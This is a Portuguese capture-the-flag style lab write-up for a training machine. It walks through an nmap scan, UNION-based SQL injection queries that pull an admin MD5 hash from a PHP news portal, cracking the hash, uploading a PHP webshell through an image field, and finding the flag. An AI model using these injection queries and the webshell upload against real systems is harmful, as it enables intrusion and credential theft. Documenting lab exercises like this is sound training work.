# Maq102 - Servidor de Publicações de Matéria em Latim — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** WEB - SQL Injection
- **Alvo:** `192.168.10.102`
- **Data:** 10/02/2026 *(extraída do log do Nmap)*

---

## 1. Reconhecimento e Varredura

Comecei executando o `nmap`:

```bash
nmap -sSV 192.168.10.102
```

```text
Starting Nmap 7.98 ( https://nmap.org ) at 2026-02-10 08:27 -0300
Nmap scan report for 192.168.10.102
PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 4.3 (protocol 2.0)
80/tcp   open  http     Apache httpd 2.2.3 ((CentOS))
110/tcp  open  pop3     Dovecot pop3d
111/tcp  open  rpcbind  2 (RPC #100000)
143/tcp  open  imap     Dovecot imapd
443/tcp  open  ssl/http Apache httpd 2.2.3 ((CentOS))
993/tcp  open  ssl/imap Dovecot imapd
995/tcp  open  ssl/pop3 Dovecot pop3d
3306/tcp open  mysql    MySQL 5.0.45
```

## 2. Descoberta e Exploração de SQL Injection

Na porta `80`, havia um portal de notícias em PHP que carregava cada matéria por meio de um índice numérico na URL.

> _[Nota: capturas de tela originais do Notion removidas neste export.]_

Forçando um erro no parâmetro GET, o conteúdo desapareceu (sem exibir erro explícito do banco), confirmando o comportamento de **SQL Injection**.

Seguindo a metodologia `ORDER BY` + `UNION SELECT`:

1. Descobri o número de colunas com `ORDER BY n`.
2. Identifiquei que as colunas `2`, `3` e `7` refletiam os resultados na página.
3. Consultei a versão do SGBD, confirmando tratar-se de **MySQL**.
4. Segui o fluxo `DATABASE → TABELAS → COLUNAS → TUPLAS`:

```sql
-- Banco de dados atual:
database()
-- Resultado: cms

-- Tabelas:
group_concat(table_name) FROM information_schema.tables WHERE table_schema = 'cms'
-- Resultado: event, log, user

-- Colunas da tabela user:
group_concat(column_name) FROM information_schema.columns WHERE table_name = 'user' AND table_schema = 'cms'
-- Resultado: user_id, user_username, user_password

-- Extração das credenciais:
group_concat(user_id, ' ', user_username, ' ', user_password) FROM user
```

Dados obtidos da tabela `user`:
- **`user_id`:** `1`
- **`user_username`:** `admin`
- **`user_password` (MD5):** `25e4ee4e9229397b6b17776bfceaf8e7`

## 3. Quebra do Hash e Upload de Webshell

Consultando o hash MD5 em [md5.gromweb.com](https://md5.gromweb.com/?md5=25e4ee4e9229397b6b17776bfceaf8e7), obtive a senha `adminpass`.

Autentiquei no painel administrativo como `admin`. Na aba **Add Event**, que permitia enviar uma imagem para acompanhar a notícia, enviei uma *shell* em PHP — que foi aceita e executada pelo servidor.

## 4. Captura da Flag

Antes de iniciar a escalação de privilégios, acessei `/tmp` e encontrei o arquivo `flag.txt` já disponível:

- **Flag:** `<FLAG_REDACTED>`
